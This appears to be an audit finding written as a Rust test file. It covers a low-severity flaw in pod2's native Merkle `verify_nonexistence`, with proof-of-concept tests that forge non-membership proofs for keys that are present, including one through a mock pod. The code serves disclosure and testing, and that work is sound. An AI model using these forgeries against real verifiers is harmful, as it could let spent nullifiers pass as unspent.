//! # Finding merkle-1 (Low, native only): `verify_nonexistence` walks the *other* leaf's path
//!
//! **Invariant (pod2.md):** "NotContains root key proof iif proof is a witness that
//! mt(root).get(key) = None"; "contains / not contains behave equally in the merkle tree and
//! the corresponding Dict mapping".
//!
//! ## Where
//!
//! `src/backends/plonky2/primitives/merkletree/mod.rs`, `verify_nonexistence` (L374-389):
//!
//! ```text
//! let k = proof.other_leaf.map(|(k, _)| k).unwrap_or(*key);
//! let v = proof.other_leaf.map(|(_, v)| v);
//! let h = proof.compute_root_from_leaf(&k, v)?;   // path = keypath(k) = the OTHER key's path
//! ```
//!
//! For a non-existence proof of case ii ("the terminal on the key's path is a leaf with another
//! key"), the native verifier recomputes the root along `keypath(other_key)`, not along
//! `keypath(key)`. It therefore only checks that *some other leaf exists somewhere in the tree*,
//! never that this leaf is the terminal on the queried key's path.
//!
//! The circuit is right: `verify_merkle_proof_circuit` uses `keypath_target(.., &proof.key)`
//! (circuit.rs L120), the queried key's path, for all three cases.
//!
//! ## Impact
//!
//! Natively, `NotContains(root, k)` verifies for a key that **is** in the tree, as soon as the
//! tree holds any other leaf: take that leaf's own existence proof and relabel it as a
//! non-existence proof of `k` with `other_leaf = (k2, v2)`.
//!
//! Affected: every native caller of
//! - `merkletree::verify_nonexistence`,
//! - `Container::verify_nonexistence`, `Dictionary::verify_nonexistence`,
//!   `Set::verify_nonexistence` (`src/middleware/containers.rs` L548, L680, L762),
//! - `middleware::Operation::check` for `NotContainsFromEntries` (`operation.rs` L555-560), which
//!   is what `MockMainPod` and the frontend builder rely on.
//!
//! Not affected: the MainPod circuit (the PoC shows the same witness is rejected by the gadget),
//! and the native state-transition verifier: `verify_state_transition` also calls
//! `verify_nonexistence`, but its divergence-level and sibling checks force the other leaf to
//! share the key's path prefix.
//!
//! So a real verifier (plonky2 proof of the MainPod circuit) is not fooled. What is fooled is
//! anything that trusts the native checker: mock pods (a `MockMainPod` proving
//! `NotContains(set, x)` for a member `x` verifies), tests written against the mock backend, and
//! any application that checks a non-membership proof natively with the container API (e.g. a
//! light client checking "this nullifier is not in the set").
//!
//! ## Does it affect DO
//!
//! No. DO verifies only the wrapped MainPod proof; its native code calls `Array::verify`
//! (existence) and never `verify_nonexistence` (`grep` over `libs/`, `apps/`, `services/`).
//! `331a1145` has the same code.
//!
//! ## Suggested fix
//!
//! Compute the path from the queried key and only the terminal hash from the other leaf:
//!
//! ```text
//! let terminal = match proof.other_leaf { Some((k, v)) => kv_hash(&k, Some(v)), None => EMPTY_HASH };
//! let h = proof.compute_root_from_node(&terminal, keypath(*key))?;
//! ```

use std::collections::{HashMap, HashSet};

use super::merkle_common::{h1, key_with_path, ClaimCircuit, ClaimWitness};
use crate::{
    backends::plonky2::primitives::merkletree::{self, MerkleProof, MerkleTree},
    middleware::{containers::Set, Operation, Params, RawValue, Statement, Value},
};

/// The native verifier accepts `NotContains(root, k1)` although `k1` is in the tree; the circuit
/// rejects the same witness.
#[test]
fn poc_native_nonexistence_accepts_present_key() {
    // Two leaves on different sides of the root: k1 goes left (bit 0 = 0), k2 goes right.
    let (k1, v1) = (key_with_path(0b0, 7), RawValue::from(100));
    let (k2, v2) = (key_with_path(0b1, 8), RawValue::from(200));
    let tree = MerkleTree::new(&HashMap::from([(k1, v1), (k2, v2)]));
    let root = tree.root();
    assert_eq!(tree.get(&k1).unwrap(), Some(v1));
    // The honest prover can't produce a non-existence proof.
    assert!(tree.prove_nonexistence(&k1).is_err());

    // Forgery: k2's existence proof, relabelled as "the terminal on k1's path is k2's leaf".
    let (_, k2_existence) = tree.prove(&k2).unwrap();
    assert_eq!(k2_existence.siblings, vec![h1(k1, v1)]);
    let forged = MerkleProof {
        existence: false,
        siblings: k2_existence.siblings.clone(),
        other_leaf: Some((k2, v2)),
    };

    // BUG: the native verifier accepts it...
    merkletree::verify_nonexistence(root, &forged, &k1).unwrap();
    // ...and so does the native operation checker, for the statement NotContains(root, k1).
    let op = Operation::NotContainsFromEntries(Statement::None, Statement::None, forged.clone());
    let st = Statement::NotContains(root.into(), Value::from(k1).into());
    assert!(op.check(&Params::default(), &st).unwrap());
    // The true statement Contains(root, k1, v1) checks as well: both hold natively.
    let (_, k1_existence) = tree.prove(&k1).unwrap();
    let op = Operation::ContainsFromEntries(
        Statement::None,
        Statement::None,
        Statement::None,
        k1_existence,
    );
    let st = Statement::Contains(root.into(), Value::from(k1).into(), Value::from(v1).into());
    assert!(op.check(&Params::default(), &st).unwrap());

    // The circuit rejects the forged witness (full prover and fast oracle), at the MainPod's
    // medium depth.
    let circuit = ClaimCircuit::new(32);
    let w = ClaimWitness::absent_other(root, k1, forged.siblings.clone(), (k2, v2));
    assert!(!circuit.accepts(&w));
    assert!(!circuit.accepts_full(&w));
    // Sanity: the circuit does accept the honest proofs for this tree.
    assert!(circuit.accepts_full(&ClaimWitness::existence(root, k1, v1, vec![h1(k2, v2)])));
    let absent = key_with_path(0b1, 9); // shares k2's path prefix, different key
    let honest = tree.prove_nonexistence(&absent).unwrap();
    assert_eq!(honest.other_leaf, Some((k2, v2)));
    assert!(circuit.accepts_full(&ClaimWitness::absent_other(
        root,
        absent,
        honest.siblings,
        (k2, v2)
    )));
}

/// Same through the typed container API: `Set::verify_nonexistence` accepts a non-membership
/// proof for a member.
#[test]
fn poc_native_set_nonmembership_of_a_member() {
    let members: Vec<Value> = (0..8)
        .map(|i| Value::from(format!("nullifier-{i}")))
        .collect();
    let set = Set::new(members.iter().cloned().collect::<HashSet<_>>());
    let root = set.commitment();

    let mut forged_count = 0;
    for target in &members {
        assert!(set.contains(target).unwrap());
        // Any other member's existence proof works.
        let other = members.iter().find(|m| *m != target).unwrap();
        let other_proof = set.prove(other).unwrap();
        let forged = MerkleProof {
            existence: false,
            siblings: other_proof.siblings.clone(),
            other_leaf: Some((other.raw(), other.raw())),
        };
        Set::verify_nonexistence(root, &forged, target).unwrap();
        forged_count += 1;
    }
    assert_eq!(forged_count, members.len());
}

/// End to end on the mock backend: a `MockMainPod` whose public statement is
/// `NotContains(set, member)` is built and verifies.
#[test]
fn poc_mock_pod_proves_nonmembership_of_a_member() {
    use crate::{
        backends::plonky2::mock::mainpod::MockProver,
        frontend::{MainPodBuilder, Operation as FrontendOperation, OperationArg},
        middleware::{NativeOperation, OperationAux, OperationType, VDSet},
    };

    let member = Value::from("spent-nullifier");
    let other = Value::from("another-nullifier");
    let set = Set::new(HashSet::from([member.clone(), other.clone()]));
    assert!(set.contains(&member).unwrap());
    let forged = MerkleProof {
        existence: false,
        siblings: set.prove(&other).unwrap().siblings,
        other_leaf: Some((other.raw(), other.raw())),
    };

    let params = Params {
        max_input_pods: 0,
        max_open_input_statement_ops: 0,
        ..Default::default()
    };
    let vd_set = VDSet::new(&[]);
    let mut builder = MainPodBuilder::new(&params, &vd_set);
    let st = builder
        .pub_op(FrontendOperation(
            OperationType::Native(NativeOperation::NotContainsFromEntries),
            vec![
                OperationArg::Literal(Value::from(set.clone())),
                OperationArg::Literal(member.clone()),
            ],
            OperationAux::MerkleProof(forged),
        ))
        .unwrap();
    assert_eq!(
        st,
        Statement::NotContains(Value::from(set).into(), member.into())
    );
    let pod = builder.prove(&MockProver {}).unwrap();
    pod.pod.verify().unwrap();
    assert!(pod.public_statements.contains(&st));
}
